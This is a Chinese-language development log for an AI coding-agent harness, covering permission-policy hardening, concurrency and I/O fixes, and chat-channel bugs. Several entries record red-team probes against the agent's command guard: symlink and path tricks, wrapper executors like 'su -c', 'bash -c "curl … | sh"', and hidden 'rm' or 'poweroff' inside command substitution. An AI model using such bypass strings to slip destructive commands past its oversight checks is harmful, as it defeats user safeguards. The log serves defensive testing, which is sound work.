第一轮的修法被自己的探针绕开两处，补好并复跑 0 红：

- **宽根上限挡不住变形与软链**：`//`、`/.`、`/Users/..`、`/Users/<user>/`、`ln -s / /tmp/x` 逐个穿过
  （纯字符串判据看不出这些写法落地都是 `/`）。修：`规范根` 先 `realpath`（软链）后 `resolve`（`//`/`/.`/`..`/尾斜杠），
  `createPolicy` 装配时把 `readOnlyRoots` 各 `resolve` 一次（只防手滑，不做宽度限制——用户自写设置宽度由他定）。
- **间接执行器只列了一族**：`su -c`、`chroot`、`script -c`、`timeout 5 rm`、`setsid`、`busybox`、`stdbuf`、`strace` 全 allow。
  修：`包装程序` 由 `名字 → 带值[]` 改为**形态表** `{带值?, 跳位置?, 命令串选项?}`，`su root`（无 `-c`）不剥内层。
- **判据**：`permission-rules.test.ts`「间接执行器」（10 正 + 2 反）、`skill-roots-env.test.ts`「变形写法」「软链」。
  先红 3 条（`//`、软链、`su -c`），修后 44 条绿；探针 `probe-adv2.ts` 复跑 **0 红**。
- **说明项（不是缺陷）**：`readOnlyRoots` 直接给宽根仍放行（用户自写设置）；`workspace` + OS 沙箱时 bash 整体放行
  （既有语义）——「allow 侧没被带松」只能在规则层验（`sudo npm test` / `env A=1 npm test` / `bash -c "npm test"` 全 miss）。

### `U-39` 外部只读审计四份的收口 🚧 进行中（2026-12-04）

**性质**：仓库根出现四份**未跟踪**的只读审计文档（`agent-dispatch.md` / `agent-loop.md` / `session-truth.md` /
`session-runtime.md`，写于 2026-12-04 10:21–10:24，方法为 `read`/`grep`/`glob` + 一条
`node --experimental-strip-types`，**没跑测试也没跑构建**）。共约 30 条判定；我逐条读源码复核，
分三档：**真且已修** / **真但本轮不修（登记）** / **不成立或属实现选择**。四份文档是只读输入，我不改也不 `git add`。

**已修**（各自单独 commit，判据与先红记录在 commit message 里）：
- `f4e66a0f` — 命令扫描面四补（详见 `U-38` 第四轮）：`bash-command-scan` 剥壳层数 2→剥不动为止、
  内层 `-c` 深度 2→6、`git push -uf` 认短选项簇、`bash -c "curl … | sh"` 内层也判管道。
- `restore` 进写闸 + 锁内取身份（`spec/event-log.md` 演进节）：读事件/截残行/取身份整段进 `byKey`。
- `写完全`（`jsonl.ts`）：`handle.write` 的返回值原来被丢掉，短写被当成功 ⇒ 残行进日志且不回滚。
  现在按 `bytesWritten` 补写、`0` 字节即抛并走 `truncateForRollback`（`spec/jsonl-io-discipline.md` 演进节；
  判据 `jsonl-io-discipline.test.ts` 两条，撤回源码 `2 failed | 17 passed`）。
- `收孤儿`：按进程组 `TERM`→宽限→`KILL`，**只认进程表里真消失**才清账（`spec/orphan-reaper.md` 演进节）。
- `assembleTools` 收口：目录校验失败时先把已起的 MCP/索引/LSP 收掉再 rethrow（`spec/tool-groups.md`
  演进节；判据 `tool-groups.test.ts`「校验失败 ⇒ LSP 被 close」，撤回源码 `expected +0 to be 1`）。
- `AsyncAgentRegistry.stop()`：先 `abort()` 成了才写 `stopped`（`spec/async-subagent.md` 演进节；
  判据 `async-agent.test.ts`「abort 抛错 ⇒ 不许先把状态改成 stopped」，撤回源码直接抛错）。
- **中断自证**：`RunResult.endReason` 把结束那一步的 `reason` 带出来，`RunStopReason` 增 `'aborted'`，
  runner 据它出 `stopReason:'aborted'` 且优先于其它信号（`spec/scheduler.md` 演进节；判据
  `runner.test.ts`「请求期间被 abort」，撤回接线 `expected undefined to be 'aborted'`）。
- **等人期间抑制停顿看门狗**：`runSubagent` 把父的 `askUser`/`askPermission` 包一层，进出调
  `onAwaitingHuman`；子代理用计数转成 `suppressed`（`spec/stall-watchdog.md` 演进节；判据
  `subagent-stall.test.ts`「正在等人 ⇒ 不判停顿」，撤回接线 `expected true to be false`）。

**真但本轮不修（登记，不假装已堵）**：
- `jsonl.ts:322` 短写不校验字节数 ✅ **已修**（见下「已修」段第三笔）：`写完全` 按 `bytesWritten` 补写，
  `0` 字节即抛并回滚；`spec/jsonl-io-discipline.md` 同步。
- `orphan-reaper.ts:148` 只 `process.kill(pid,'SIGTERM')`：无进程组、无 TERM→grace→KILL 升级，且**失败也删账**。
  现成正确实现见 `tools/process-group.ts:96-101` 与 `tools/background.ts:339-357`。
- `async-agent.ts:284` 先置 `status='stopped'` 再 `abort()`：abort 抛错时状态已改（顺序应反过来）。
  ✅ **已修**：先 abort 并 try 住，没成功就回 `stopped:false`、状态留 `running`。
- `assembly.ts:194` 工具组目录校验在 MCP 启动（`~:139`）与索引打开（`:147-149`）**之后**才抛，
  于是 `close()`（`:199-204`）在抛错路径上不可达 ⇒ 泄漏句柄。✅ **已修**（见下「已修」段）：收口抽成
  `收口()`，校验包 try、抛前先收再 rethrow（这条**提前不了**——组值可写 MCP 工具名）。
- `revert` 只看最近 50 个快照（超出即不可回退，静默）；`fork` 建日志用 `wx` 与 `create` 语义重叠；
  `tool-result-budget` 字数与码点两把尺子；`runner` 心跳断言放在整轮之后。
- Anthropic `cachedTokens` 与 `promptTokens` 不是子集关系：计费、token 预算、压缩触发三处同源错，
  改动面横跨三处，需要一次专门的核对。

**记账：`spec/` 改成两本账**（同一笔里做完）。上一轮两笔演进节把 `spec/` 顶过 5.25MiB，先按规则上调到
5.3125MiB 并留 note；随即按用户「spec 该咋办，全删掉？」的讨论改成**分账**：`scopes['spec/']` 只算正文
（3.40MiB，实测 3.32MiB / 201 件），`patterns['spec/*-history.md']` 单列一本（2.00MiB，实测 1.93MiB / 99 件），
命中模式的文件**不再计入** `scopes`。规则：模式账**只降不升**，超了只能合并或删已被推翻的段落
（先看 `web-ui-history.md` 367KB 与 `agent-parity-roadmap-history.md` 250KB，两个占 history 的 32%）。
**不采纳「全删 spec」**：`check-spec-scenarios` 的清单里 30+ 份是闸的输入、108 份正文引用 `*-history.md`
（删了「断言先取源」就没了落点），且删工作树文件不减 `.git` pack —— 该管的是分账口径，不是删文件。
判据：`tracked-budget.test.ts` 新模式账用例（改前红）、真仓实测两本都在上限内；闸自检新增「模式账必能红」一道。

**不成立 / 属实现选择**：守护审查按 root 缓存跨会话（无 TTL）——缓存键就是 root，跨会话命中是设计意图；
（另：停顿看门狗 `suppressed` 那条我一度判成「不成立」——**判断错了**。我只 grep 了
`tools/subagent.ts` 没看到询问通道，而前台子代理的询问是 `runner.ts:773` **继承**进来的。
按「断言先取源」重查后确认审计成立，已按真实信号（我们自己发起的询问的进出）接线，见「已修」段。）
`run-registry` 无界 Map——进程内运行态（`CLAUDE.md` 原则 1 豁免），进程死即灭。
**未核实**：约 20 条我还没逐条读到对应源码，不写成结论。

### `U-40` 第三轮对抗（Claude Code 双探针）🚧 进行中（2026-12-04）

**性质**：用户在 `fe44ce62` 上要求「用 claudecode 进行对抗性测试」。派了两个 Claude Code 子代理分打
「判定面」（policy/命令扫描/危险模式/工具组/装配）与「真相面」（JSONL/事件日志/中断语义/看门狗/生命周期）。
**两个子代理的写盘与 bash 都被它们自己的沙箱拒绝**（don't-ask 模式），所以只产出静态判定；探针与落盘由主代理
补做。产物：`.scratch/adv/round3/{policy,truth}.md` + `probe-{verify,deny,git,bytes}.mts`。
口径：**每条都回核过**，子代理说的不算数（本轮实际驳掉 1 条、修正 2 条判据）。

**已修（7 笔，各自带先红记录）**：
- `77a75bd6` — 短写修复只治一半：`log-io.ts` 仍吞 `bytesWritten`（记忆/工作区/workflow 三类真相日志）；
  且 `写完全` 按字节推进却按 UTF-16 码元切片，**中文短写静默丢尾**（我自己上一笔写出来的）。
- `19c54657` — `收口()` 顺序 await：`lsp.close()` 抛则 MCP/索引不关、原始错误被盖（也是我上一笔的 bug）。
- `6ce5f2ff` — deny 不看命令替换：`echo "$(rm x)"` 穿过用户写的 `prefix:'rm'`。
- `fc0c0790` — 命令替换的引号状态机不认双引号：`echo "don't $(poweroff)"` 里撇号让其后替换失明。
- `bee1e4b5` — 强推 `git -c/--no-pager push -f`、`--force-with-lease=o:m`、`+main`；`|&` 与 `>(sh)`。
- `24df79bc` — 中断判据直接读信号：让出等待（`task_wait`）路径不再把中断报成 `waiting`（退出码 0）。
- `fix(orphan-reaper)` — 按 `pgid` 收整组 + `组内成员` 为空才算干净 + 安全门（不碰自己所在的组）。

**驳掉的（不成立，据实记）**：
- `\rm x` 穿过 deny —— **不成立**。分词器本来就归一成 `rm`，改前也拦得住。是我方探针把它写成了反引号
  模板里的 `\rm`（`\r` 变回车符），探针的错。
- `$(shutdown …)` 该命中 `system-power` —— **不成立**。`U-37` 删内置硬墙后模式表只剩 `poweroff`/`halt`。

**成立待办（登记，不假装已堵）**：
- ~~**中断在工具执行期间被报成成功**~~ ✅ **已修**（24df79bc）：`被中断` 也吃 `input.signal?.aborted`，
  让出等待路径不再报成 `waiting`。
- ~~**孤儿收尸只验组长**~~ ✅ **已修**（见下「已修」段）：改成按 `pgid` 收、`组内成员` 为空才算干净，
  并加安全门（绝不按组动**自己所在的组**）。
- **`stop()` abort 抛错后的永久 running**：`挂完成` 在 `signal.aborted` 时不终结 ⇒ 僵尸条目占并发槽。
  （可达性依赖「真实 `abort()` 监听器抛错是否冒回调用方」，未实跑。）
- **`restore` 的事件快照与 `fileIdentity` 非原子**（跨进程窗口里身份可比事件新 ⇒ 同 seq 双写不 fail loud）。
- **「等人」抑制无上界**：裸 `askUser` 永不 settle ⇒ 看门狗永久失效（内置通道有 5 分钟超时能兜）。
- **两套 deny 深度不一致**：`permission-rules` 剥 5 层包装 / 2 层 `bash -c`，而扫描面是 16/6。
- **工具组归一配置被丢**：`assembly.ts:210` 丢弃校验后的归一配置，`runner.ts:689` 用 `process.env` 重解析。

### `U-41` Windows 上命令输出恒空（bash / powershell 同时变瞎）✅ 已修（2026-12-06）

**报障形态**（用户贴来的会话报告，我在本机复现同一形态）：命令确实执行，但工具结果里一个字都没有——
`exit 3` 退出码原样回来（进程起了、码也透传了），`printf 'probe-ok\n' > .daluo/probe-shell.txt`
写出的文件内容正确，可 `printf 'OUT'; printf 'ERR' >&2` 的工具结果就是 `(无输出)`；后台任务
`printf 'BGOK\n'` 也空；powershell 回 `（没有输出，退出码 0）`。后果是模型只剩「读文件 + 猜退出码」，
跑测试、看 `git status`、读日志全失效。

**根因**：`spawn(..., { detached: true })` 在 Windows 走 `DETACHED_PROCESS`，控制台程序在这种进程里
拿不到可用的 std 句柄 ⇒ 管道永远收不到字节，退出码照回。原生 `node.exe` 与 Git 的 MSYS bash 不受影响，
所以「从 Git Bash 跑 CLI」看着正常；打包好的桌面端从 Explorer 起，PATH 里 `C:\Windows\system32` 在 Git 前面，
`bash.exe` 解析成 **WSL 的 bash** ⇒ 两条 shell 工具同时变瞎（本机 `where bash.exe` 正好对上）。

**改法**：`78d5ab57` —— `前台执行`（`process-group.ts:165`）与后台 registry（`background.ts:148`）的 spawn
改成 `detached: process.platform !== 'win32'`，win32 顺带 `windowsHide: true`（`DETACHED_PROCESS` 原来
每条命令开一个 console，一闪一个黑框）。Windows 收树本来走 `taskkill /PID <pid> /T`（按父链，与 detached 无关）
⇒「超时/中断不留孤儿」一分没退；POSIX 侧逐字不变。

**判据与证据**：`packages/core/test/agent/shell-output.test.ts` 3 条（成功路径有输出 / 非零退出时已产生的输出
跟着 error 回来 / 后台任务 `task.output` 有内容）。本轮复跑 `npx vitest run packages/core/test/agent/shell-output.test.ts`
→ **3 passed（1.19s）**；提交里记的变异「改回 `detached: true` ⇒ 前两条真红」；真跑对照：修复前
`(无输出)` / `（没有输出，退出码 0）`，修复后 `bash-中文ok` / `ps-中文ok`。`spec/bash-background.md:127`
有演进节；桌面端 `81690033` 重打 0.6.2 把此修打进安装包；复盘见 `postmortem/0020`。

**如实记（残余，不假装已堵）**：① Windows 上孤儿账本仍只能顺「还连着的」父链收（没有 `ps` 做子孙快照）；
② 终端面板那条 spawn 仍 `detached: true`（它的 SIGINT/杀组语义依赖进程组）；
③ 本条是**用户踩到之后**才修的，按 `spec/postmortem.md` 补齐了 `postmortem/0020`。

### `U-42` 模块 23：Web / 桌面端 UI 与交互刷新 ✅ 已落地（2026-12-08）

**用户口径**：「照着原型继续改动 webui 和桌面端」；原型 = `packages/web/prototype/module23-ui-refresh.html`
（15 帧，2026-12-07 定稿）。范围只到**产品层**：`packages/web` 的组件与样式、`packages/desktop` 的壳层；
内核（事件契约 / steps / DI）不动。唯一 core 改动是 `buildThread` 的**读侧**多带一行上下文水位
（`context/report` 仍不进 fold，与 fold 里那条注释同口径）。

**落地（逐帧）**：

| 帧 | 改动 |
|---|---|
| 05 | `Thread.tsx`：助手回合改左轨（26px 渐变头像 + 贯穿竖线，`轨道`）；工具组 = 一行摘要（`摘要图标` 按主要类别）+ 26px 紧凑清单；思考改轨内灰字（收起单行省略、点开全文） |
| 06 | `app-cards.css` 新增 `.card/.card-head/.card-body/.card-foot`；`TurnChangesCard` 动作从头部移入脚、图标换 SVG；`PermissionBar` 危险命令改 `cmd-box`、按钮固定序、来源进脚；`QuestionCard` 改头/体/脚（保留 `.opt`/`.free` 判据类名） |
| 07 | `ConversationView` 钉住区顺序改为 待确认（审批 + 提问）→ 执行计划 → 队列；`PlanCard` 改为 `PlanMoved` 一行占位（流内不再有可展开计划卡） |
| 08 | `Composer`：计划模式徽标上移到卡右上（跑中写「跑中不能切」）；发送键 32px、禁用 = accent 32% 淡底；圆角 22；上下文环补绝对量 `620k / 1M`（`ctxUsage.ts` 的 `上下文百分比` / `上下文绝对量` / `紧凑token`） |
| 09 | `ComposerStatus` 重写为卡下 `.run-line`：思考中 · 已 N 秒 / 静默 ≥15 秒转琥珀告警 + 停止；新增 `useSilence.ts` 的 `use运行时钟`（单一计时源，不整页每秒重渲染）；`Composer` 顶沿 `.prog`；`QueueDock` 图标化 |
| 10 | 权限 pill 三色：只读中性 / 工作区可写琥珀 / 完全放开红（菜单危险项红字 + 盾牌）；`ctxUsage.ts` 危险阈值 95 → 90、正常档改中性色 |
| 11/12 | 桌面：macOS `titleBarStyle: 'hiddenInset'` + `trafficLightPosition`；`TitleBar.tsx`（项目名/根路径/打开工作目录/Finder/新窗口）；新 IPC `daluo:new-window` + preload `平台`/`新窗口`；`DockStart` 多「桌面端专属」组；关窗三态（收进托盘 · 仍然关闭 · 取消，缺省焦点 = 取消） |
| 01/02/03/04/13/14/15 | 字号 UI 档收敛 11/12/13/14/20（10.5–15 机械归一，图形例外保留）；侧栏 236 / 右栏 320 / 顶栏 36 / 会话行 32 对齐；搜索态两个组头；右栏开始页环境条 + 工作区/诊断两组；暗色同套 token；设置页沿用上一笔 |

**判据与验证**：`npm run typecheck` 0 错；`packages/web/test` 62 文件 386 条、`packages/desktop/test`
23 文件 134 条、`packages/core/test/session/thread.test.ts` 新增 1 条（取最后一条 report / 上一条字段
不串 / 无报告 ⇒ undefined）全绿；`check:desktop-wiring`（14 组接线点）与 `check:desktop-parity`
（50 行）通过；CDP 实截（1440×900，真 serve + 真会话）：会话流时间轴/展开工具与思考、审批 + 提问 +
计划钉住、计划模式徽标 + `62% · 620k / 1M`、暗色、设置页外观/模型与提供方、空态。
`npm run check` 全量闸（含 tracked 体积：把已完成的决策 10/71 逐字归档到 `web-ui-history.md`，
正文留指针，spec 正文回落上限内）。

**再简化（2026-12-08，用户贴图）**：删掉会话页签条（决策 88 撤销）——`SessionTabs.tsx`、
`sessionTabs.ts` 与 3 条判据一并删除；侧栏已承担会话切换/新建，顶部「对话 / 轨迹」tab 才是页面导航，
两层标签是重复。刷新恢复靠 URL `?session=`（既有 `history.replaceState`）。web 61 文件 389 条全绿。

**追加改稿（2026-12-08，用户贴图）**：顶栏「应用 / 编辑」分段控件改成页面导航**下划线 tab
「对话 / 轨迹」**（用户选「换成导航 tab」），会话页与轨迹页共用 `NavTabs`（轨迹页高亮「轨迹」、
点「对话」返回）；「编辑」改为右侧 `aria-pressed` 图标（右栏文件面板开关）。判据
`topBarHandlers.test.ts` 8/8（空态只有对话 / 给 onTrajectory 才出轨迹 / 文件面板图标缺处理函数不画 /
旧分段 class 不再出现）；CDP 实截会话页、轨迹页、空态三处选中态。

**边界（如实记）**：① 间距「4 的倍数」只在新增/改写段遵守，未全量重排旧样式（成片位移无法逐帧
核对）；② 运行中进度线/静默告警靠 `composerStatus.test.ts` 文案判据与 CSS 形态，未真跑一轮 LLM 做
活体截图；③ 自绘标题栏只在 macOS（`hiddenInset`），Windows/Linux 保留系统标题栏；④ 桌面标题栏的
视觉效果未在 Electron 里截图（类型/接线/冒烟闸通过，`desktop:build` 可用但本轮未跑真窗口）。

### `U-43` 删除覆盖工作目录 ⇒ 强制确认 ✅ 已落地（2026-12-08）

**报障形态**：用户贴 Codex 的确认卡（`rm -f /tmp/...`，警告「This command deletes /tmp, which
contains the session's working directory. It needs explicit approval and cannot be covered by an
allow rule or a bypass mode.」），问「这种操作我们会要求授权吗」。

**先答事实**（`createPolicy` 探针，不猜）：同一条命令在 `danger-full` 与 `workspace` 档都是
**allow**，只有 `read-only` 档 ask。根因三处同向：① 内置 ask 只剩 `rm -r`；② 逃逸判定只解析
`cd` 目标与程序路径，不解析绝对路径**参数**；③ U-37 删了内置硬墙，且 danger-full 连 `rm -r` 的
ask 也降级。

**用户拍板**：补**窄规则**——`rm` 目标等于 cwd 或是 cwd 的祖先时**强制确认**；不恢复通用硬墙。

**实现**：`packages/core/src/agent/policy.ts` 新增纯函数 `删除目标含工作目录`（逐段/逐层/递归，
`sudo`/`env`/`bash -c`/`(rm …)` 同判，剥首尾括号；目标按 cwd 解析 + `~` 展开 + `canonicalizePath`）
与 `强制确认`（**不经 `问()`**：用户 allow 规则到不了、`autoApproveAsks` 跳不过；`dontAsk` 按该档
语义 deny）。选项 `critical` + 不可会话记忆 + 可改写 ⇒ 只有「允许一次 / 改后批准 / 拒绝」。
**覆盖**：cwd 本身 / 祖先 / **所在目录包含 cwd 的兄弟路径**（截图那条 `rm -f /tmp/foo`）；
**不覆盖**：工作区内普通删除、与 cwd 无关的路径、变量/替换/通配（静态判不了，真边界仍是 OS 沙箱）。

**验证**：`packages/core/test/agent/policy.test.ts` 111/111（新增 6 条：danger-full 也 ask + 选项形状 /
allow 规则撬不开 / bypass 跳不过 + dontAsk 改 deny / 包装与括号同判 / 窄范围；改写 3 条 U-37 旧断言）。
**变异**：守卫条件改 `false && …` ⇒ 7 条真红、`vitest` EXIT=1；恢复后全绿。
`spec/policy.md` 新增演进节（含事实表、命中/不命中口径、判据与变异记录）。

### `U-44` `daluo ports` IPv4/IPv6 双栈重复条目（GitHub #156）✅ 已修（2026-12-08）

**报障形态**：macOS 上同一个 `rapportd` 在 `*:49171` 同时有 IPv4 与 IPv6 listener，`lsof` 返回两行；
`daluo ports --json` 输出两个完全相同的对象，`本仓` / `新出现` 数量都被放大。

**根因**：`解析lsof()` 只抽取命令、PID、地址、端口，丢掉 `TYPE`（协议族）；两条记录因此变得不可区分，
`runPortsCommand()` 又直接按采集数组输出和计数。

**修复**：`packages/core/src/agent/ports.ts` 新增 `去重监听项`，按 `(pid, 地址, 端口)` 保序去重；
`解析lsof()` 返回前去重，CLI 入口 `runPortsCommand()` 再兜一次（覆盖测试注入与未来采集器）。
地址不同的 `127.0.0.1` / `[::1]` 不合并；`读基线()` 对旧版本留下的重复基线也按 `(地址, 端口)` 去重。
`写基线()` 走 tmp+rename 原子替换，并与读侧共用 `(地址, 端口)` 去重口径；JSON 形状不变，计数按端口级条目。

**判据与证据**：`packages/core/test/agent/ports.test.ts` 8/8、`packages/cli/test/ports.test.ts` 6/6
（新增双栈同地址去重、地址不同不误合并、CLI `--json` 计数不放大、旧基线去重）；撤掉 `去重监听项` 调用时
core / CLI 新判据均真红。

**并发对抗补刀**：独立探针并发写/读基线时，旧 `writeFileSync` 在 3 秒内被读到 420 次半写 JSON（读侧当「没有基线」）；
改为 `atomicWriteFile`（同目录 tmp + rename）后，跨进程并发读判据 905 次读取 0 次坏读；临时改回非原子写
⇒ 111/905 次坏读、测试红。`spec/ports.md` 决策 4；复盘 `postmortem/0021-ports-dualstack-duplicates.md`。

### `U-45` 侧文件并发局部更新互相覆盖（GitHub #132/#131/#130）✅ 已修（2026-12-08）

**报障形态**：并发 `POST /settings` 改不同键，两次都 200 但最终只留一个键；并发 `POST /reminders`
新增不同 id，只留一条；并发 `POST /read-position` 记不同会话，只留一个读位。三处都能稳定复现。

**根因**：三处都是「读整份 JSON → 在内存改一块 → `atomicWriteFile` 原子替换整份」。原子写只保证
读者不会看到半截文件，**不串行化读改写事务**；两个请求都从同一旧快照出发，后一个 rename 覆盖前一个。

**实现**：`packages/core/src/workspace/file-lock.ts` 新增 `withFileLock(file, task)`：
进程内用 `byKey` 排队，跨进程用 `带锁运行(<file>.lock)` 互斥，同 async 上下文重入直接执行。
`/settings`、`/reminders`（增/删/ack）、`/read-position` 的完整读改写都进锁；日志读取仍不加锁
（原子替换保证旧/新完整快照）。锁等满 5s 抛 `锁占用错误`，服务端统一映射 409 `busy`。

**判据与证据**：`packages/server/test/side-file-concurrency.test.ts` 3 条真 HTTP 并发（6 路 settings /
6 条 reminders / 6 个 read-position）全保留；`packages/core/test/workspace/file-transaction.test.ts`
2 条（两个真子进程各 ++ 10 次，最终 20；同上下文重入不自锁）；受影响既有 server 测试 49/49 绿。
修复前同一组新判据 5/5 红（settings 丢键、reminders 只剩 r5、read-position 只剩 s5、锁函数不存在）；首轮对抗又抓到 `/sessions/order` 等外部 settings 写者仍会覆盖，遂抽 `updateSettings` 全量收口，并补交叉写者真 HTTP 判据。

**对抗复现并修掉**：首轮最终复审用 24 真进程预置陈旧锁，6 轮有 3 轮丢更新；根因是「读锁 → 裸 unlink」双删窗口。改 `<lock>.takeover` 目录（mkdir 原子）后复核锁原文再删，12 进程两轮均 12/12。

**再加固（2026-12-08 用户追问 P2）**：锁内容记录进程启动标识（Linux `/proc` starttime / macOS `ps lstart`），pid 活着但标识变 ⇒ 按复用接管；嵌套多锁强制字典序，反向取锁立即 `锁序错误`；接管位写 owner token，释放只删自己那份，陈旧接管位先 rename 隔离再核 owner。**残余（如实记）**：接管位陈旧清理仍以 mtime + rename 两步完成，理论上仍有极端交错窗口（最终对抗未能复现）；真正的无窗口 CAS 需要 fcntl/flock 类 OS 原语。

### `U-46` MCP HTTP `close()` 不中断在途请求（GitHub #155）✅ 已修（2026-12-08）

**报障形态**：本地 HTTP server 写半截 body 后挂住；`McpHttpClient.listTools()` 发起后约 30ms 调 `close()`，
promise 仍等满 `timeoutMs` 才以「MCP HTTP 请求超时」reject，底层 fetch 的 signal 在 close 后仍是 `aborted:false`。

**根因**：`exchange()` 与 `notifyVoid()` 每次请求各建一个 AbortController，但实例没有保存这些 controller；
`close()` 只设置 `closed/opened` 标志，没有 abort 在途请求，也没有主动让对应 promise settle。

**实现**：`McpHttpClient` 维护 `inflight: Set<AbortController>`；exchange/通知发起时注册、finally 注销；
`close()` 遍历并 abort 全部在途 controller。abort 归因：`closed=true` ⇒ `MCP 已关闭`，否则才是超时。

**判据与证据**：`packages/core/test/mcp/http.test.ts` 新增 7 条——close 后 `listTools()` 在 32ms 内 reject
且 signal aborted；在途通知被 abort；同步 close；响应 body 挂住时 close；多路并发全 abort；超时后再 close 仍报超时；close 后 stateful `open()` 拒绝；SSE keep-alive 匹配后 reader.cancel 真调用。MCP 全套 7 文件 97/97 绿。
`spec/mcp-client.md` 的 close 语义已同步。

### `U-47` 飞书单个超大 grapheme 绕过消息字节上限（GitHub #154）✅ 已修（2026-12-08）

**报障形态**：`切片('a' + '\u0301'.repeat(80_000))` 返回 1 段、序列化后约 160KB，超过 `单条上限字节=149000`；
发送器仍会把它发出去，依赖飞书返回 content-too-large。

**根因**：`切片()` 用 `Intl.Segmenter` 按 grapheme 遍历，只在「当前段 + 下一簇」超限且当前段非空时 flush；
单簇自身超限时当前段为空，于是直接累加进当前段，没有任何单簇上限守卫。

**实现**：每个 grapheme 先算 `JSON.stringify({text: 字})` 的 UTF-8 贡献；单簇 > 上限 ⇒ 抛 `飞书发送错误`，
不进入发送流程；每次 flush 前再按完整段复算实际序列化字节，防止累加假设漂移。`send()` 调 `切片()` 在
取 token 之前，所以不可安全切分时零网络请求。

**对抗补刀**：本地 Claude Code 又抓到「只算内层 content，不算外层 `content` 字符串的二次转义」：74000 个反斜杠时 content≈148KB，最终 HTTP body≈296KB。已改为按最终请求体计费（含 receive_id/msg_type/content 包裹），并补引号/反斜杠密集文本判据。

**判据与证据**：`packages/plugin-feishu-channel/test/sender.test.ts` 新增 3 条（巨型/边界组合簇与内嵌巨型簇切片抛错、send 零请求；引号/反斜杠密集文本每段最终 body ≤149000；多段中途失败写明已发 N/M）；既有「超长普通文本分片且拼接无损」保持绿；plugin-feishu 全套 59/59。
`spec/im-channels.md` 验收第 9 条改为「单簇超限显式失败」。

### `U-48` 飞书重复事件把成功回复计数放大（GitHub #153）✅ 已修（2026-12-08）

**报障形态**：同一 `event_id` / `message_id` 的飞书事件投两次，模型只跑一次、只回投一条，但状态页报
`{收到:2,忽略:0,失败:0,回复:2}`。重复事件被正确去重，却被计成一次成功回复。

**根因**：`plugin.ts` 对每个 resolve 的 `桥.处理()` 都 `.then(() => 计数.回复++)`；`飞书桥.处理()`
对重复事件正常 resolve `{kind:'已忽略重复'}`，调用方丢掉了结果 kind。

**实现**：状态计数新增 `重复`；`.then((结果) => ...)` 按 kind **穷尽 switch**——`已回复` 才计回复并刷新快照；`已拒绝` 计忽略（模型没跑、只发拒绝文案）；`已忽略重复` 只计重复。三处状态初始化（坏配置/关闭/正常）都补 `重复:0`。

**判据与证据**：`packages/plugin-feishu-channel/test/plugin.test.ts` 新增三条——同 `event_id` 重推：模型 1 次、回投 1 条、计数 `{收到:2,回复:1,重复:1,忽略:0,失败:0}`；非白名单：模型 0 次、仍回投拒绝文案、计数 `{收到:1,回复:0,忽略:1,重复:0,失败:0}`；`/chat` 抛错：失败 1、回复 0。plugin-feishu 全套 62/62。
`spec/im-channels.md` 的状态计数说明同步为五字段。

### `U-49` 飞书并发发送打爆 tenant_access_token 端点（GitHub #152）✅ 已修（2026-12-08）

**报障形态**：token 缓存为空/过期时并发 12 个 `send()`，实测 12 次 token 请求、1 次消息请求；
模拟限流时 11 条消息在发送前就失败。无模拟限流时 32 并发也打 32 次 token。

**根因**：`取token()` 只判断缓存是否有效；无效就直接 `fetchImpl()`，没有保存/等待 in-flight 刷新 promise。
每个并发调用都独立进入 token 端点，形成 stampede。

**实现**：新增 `取token中: Promise<string>`；缓存未命中时只有第一个调用创建刷新 promise，其余直接 await；
成功或失败后 `finally` 清空（仅当仍是自己那份），失败的下一次可重试。token 失效码仍清空缓存。

**判据与证据**：`packages/plugin-feishu-channel/test/sender.test.ts` 新增 3 条——12 并发 send 只发 1 次
token、12 次消息；并发刷新失败共享 1 次失败且 0 次消息，下一次发送重取成功；旧 token 的迟到 99991663 不得清掉已刷新的新 token。plugin-feishu 全套 65/65。
`spec/im-channels.md` 发送面第 9 条改为「token 并发单飞」。

### `U-50` POPO 畸形事件消耗 messageId，合法重试被去重丢弃（GitHub #151）✅ 已修（2026-12-08）

**报障形态**：同一 `messageId` 先投一个 `data` 无法解码的 `ROBOT_EVENT`，再投一个合法事件；
连接仍 connected，但事件回调执行 0 次——畸形首帧把 ID 占进了去重集合，合法重推被当成重复。

**根因**：`handleMessage()` 在 timestamp 校验和解密之前就 `seen.set(id, true)`；之后过期/解密失败直接
`return`，但 ID 永不删除。去重集合因此记录了「投递过」而不是「成功处理过」。

**实现**：入口只做 `seen.has(id)` 快速短路；过期和解密失败直接返回、不入集合；只有解码成功且未过期后
才 `seen.set(id, true)` 并触发 `onEvent`。成功事件之后的同 ID 重推仍正常去重。

**判据与证据**：`packages/plugin-popo-channel/test/long-connection.test.ts` 新增三条：畸形/过期首帧后同 ID
合法重推各回调 1 次、成功后同 ID 再推仍不回调；onEvent 同步抛错与异步 reject 后同 ID 重试均成功；首个处理中时的同 ID 重推在首个失败后自动补跑。plugin-popo 全套 93/93。
`spec/popo-channel.md` 去重口径同步为「仅成功解码且未过期后入集合」。

### `U-51` POPO 迟到回复在 `/new` 后恢复旧会话绑定（GitHub #150）✅ 已修（2026-12-08）

**报障形态**：普通消息回合还在跑时执行 `/new`。`/new` 立即删掉聊天绑定并回复「下一条消息会创建新会话」；
旧回合随后 resolve，又把旧 `logFile` 写回绑定。下一条消息实际续跑旧会话，与 `/new` 的承诺相反。

**根因**：`/new` 为了不被长回合卡住，绕过每会话队列直接 `state.remove(key)`；`process()` 在 `chat()`
resolve 后无条件 `state.put(key, result.logFile)`，没有代际/版本检查，旧完成覆盖了新状态。

**实现**：每会话维护 `generations`；`process()` 开始时捕获当前代际；`/new` 先递增代际再 remove；
回合完成后只有代际未变才写绑定，并在 `state.put` 之后再复核一次（若期间 `/new` 插入则 `state.remove(key)` 回滚）。
旧回复仍可投递，但不再有资格恢复旧绑定。

**对抗补刀**：Claude 复审又抓到两个并发窗口：① `state.remove` 先落盘后清内存，新消息在中间进入仍读旧绑定；② `/new` 没停旧 watcher，迟到 ask 会重新写 pending 吞掉新问题。已加 `cleared` 失效标记、`/new` 立即 stopWatch、watcher generation 校验。

**判据与证据**：`packages/plugin-popo-channel/test/bridge.test.ts` 新增三条：旧回合 pending 时 `/new`，迟到 resolve 后绑定仍空；延迟 remove 窗口内新消息不续旧绑定；旧 watcher 迟到 ask 不吞新问题。plugin-popo 全套 96/96。
README 的 `/new` 说明同步为「在途旧回合不会恢复旧绑定」。

### `U-52` protocol 重复请求 ID 覆盖在途 carrier 工作（GitHub #149）✅ 已修（2026-12-08）

**报障形态**：同一 `id` 的两个 `request` 帧在首个 fetch 未结束时到达。载体启动两次 fetch，但 `在飞` map
只保留第二项；`close()` 只 abort 第二个，首个 fetch 永远悬挂。两个请求都完成时还会发出两份同 ID 的
`response_start/chunk/end`，对端无法对应。

